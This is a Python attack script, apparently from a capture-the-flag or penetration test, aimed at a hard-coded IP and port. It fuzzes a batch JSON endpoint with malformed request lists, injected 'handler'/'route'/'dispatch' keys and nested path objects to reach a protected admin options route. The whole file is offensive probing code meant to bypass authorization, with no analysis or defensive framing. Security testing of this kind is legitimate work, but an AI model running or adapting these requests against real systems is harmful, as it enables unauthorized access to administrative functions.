# -*- coding: utf-8 -*-
import json, requests, itertools
B = "http://110.42.47.164:32092"
ADM = "/lp-json/lp/v2/admin/options"
STA = "/lp-json/lp/v2/admin/stats"
PING = "/lp-json/lp/v2/ping"
S = requests.Session(); S.headers.update({"Connection": "close"})

def batch(obj, note=""):
    try:
        r = S.post(B + "/lp-json/lp/v2/batch", data=json.dumps(obj), timeout=20,
                   headers={"Content-Type": "application/json"})
        t = r.text
        try:
            j = json.loads(t)
            rs = [(x.get("status"), (x.get("body") or "")[:60] if isinstance(x.get("body"), str) else json.dumps(x.get("body"))[:60]) for x in j.get("responses", [])]
            print("[%s] %s -> %s" % (note, r.status_code, rs))
        except Exception:
            print("[%s] %s RAW %s" % (note, r.status_code, t[:300]))
    except Exception as e:
        print("[%s] EXC %s" % (note, e))

# 1. requests as JSON object with weird keys
print("=== object-form requests")
batch({"requests": {"a": {"path": PING}, "b": {"path": ADM}}}, "obj keys a,b")
batch({"requests": {"0": {"path": PING}, "1": {"path": ADM}}}, "obj keys 0,1")
batch({"requests": {"1": {"path": ADM}}}, "obj key 1 only")
batch({"requests": {"2": {"path": ADM}, "0": {"path": PING}}}, "obj keys 2,0")
batch({"requests": {"-1": {"path": ADM}}}, "obj key -1")
batch({"requests": [{"path": "bad"}, {"path": ADM}, {"path": PING}]}, "baseline X,ADM,P")
batch({"requests": {"x": {"path": "bad"}, "y": {"path": ADM}, "z": {"path": PING}}}, "obj X,ADM,P")

# 2. entries that are not objects
print("=== non-object entries")
batch({"requests": ["bad", {"path": ADM}]}, "string entry")
batch({"requests": [None, {"path": ADM}]}, "null entry")
batch({"requests": [[ADM], {"path": ADM}]}, "array entry")
batch({"requests": [123, {"path": ADM}]}, "int entry")
batch({"requests": [True, {"path": ADM}]}, "bool entry")

# 3. explicit handler-ish keys
print("=== handler-ish extra keys")
for k in ["handler", "route", "endpoint", "to", "target", "name", "action", "run", "method", "type", "call", "handler_name", "dispatch", "cb", "fn"]:
    batch({"requests": [{"path": PING, k: ADM}]}, "%s=ADM" % k)

# 4. handler key as full route name variants
print("=== handler value variants")
for v in ["admin/options", "admin_options", "options", "ADM", "admin"]:
    batch({"requests": [{"path": PING, "handler": v}]}, "handler=%s" % v)

# 5. nested object as path with handler hint
print("=== path object with handler inside")
batch({"requests": [{"path": {"path": PING, "handler": ADM}}]}, "pathobj")
